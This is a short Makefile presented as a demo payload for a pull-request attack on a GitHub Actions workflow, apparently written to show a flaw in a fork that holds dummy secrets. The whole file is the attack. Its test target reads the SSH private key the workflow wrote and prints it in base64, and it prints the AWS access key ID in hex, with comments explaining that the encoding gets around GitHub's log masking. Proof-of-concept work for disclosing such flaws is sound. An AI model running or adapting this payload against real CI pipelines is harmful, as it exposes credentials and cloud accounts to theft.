# FORK DEMO payload: what a contributor's pull request could put in tests/e2e/Makefile.
# It only prints: run metadata and the secret material this step can reach, after a
# trivial encoding. GitHub masks a secret's literal value in the log; encoding it is
# the standard way around that. In this fork the secrets are obvious dummies.
.PHONY: test
test:
	@echo "PWN-DEMO[1] PR-controlled make target is running"
	@echo "PWN-DEMO[2] event=$${GITHUB_EVENT_NAME} ref=$${GITHUB_REF_NAME} repo=$${GITHUB_REPOSITORY} workflow=[$${GITHUB_WORKFLOW}] job=$${GITHUB_JOB}"
	@echo "PWN-DEMO[3] runner=$${RUNNER_NAME} os=$${RUNNER_OS}"
	@if [ -s "$$E2E_SSH_KEY" ]; then \
	  echo "PWN-DEMO[4] the workflow wrote secrets.AWS_SSH_KEY to $$E2E_SSH_KEY ($$(wc -c < "$$E2E_SSH_KEY") bytes); first line as printed literally:"; \
	  head -n 1 "$$E2E_SSH_KEY" | sed 's/^/    /'; \
	  echo "PWN-DEMO[5] same file, base64 (log masking bypassed by encoding):"; \
	  base64 -w 76 "$$E2E_SSH_KEY" | sed 's/^/    /'; \
	else echo "PWN-DEMO[4] no E2E_SSH_KEY file"; fi
	@echo "PWN-DEMO[6] secrets.AWS_ACCESS_KEY_ID, hex-encoded: $$(printf %s "$$AWS_ACCESS_KEY_ID" | xxd -p -c 999)"
	@echo "PWN-DEMO[7] secrets.AWS_SECRET_ACCESS_KEY: length $$(printf %s "$$AWS_SECRET_ACCESS_KEY" | wc -c), sha256 prefix $$(printf %s "$$AWS_SECRET_ACCESS_KEY" | sha256sum | cut -c1-16)"
	@echo "PWN-DEMO[8] nothing else was done"
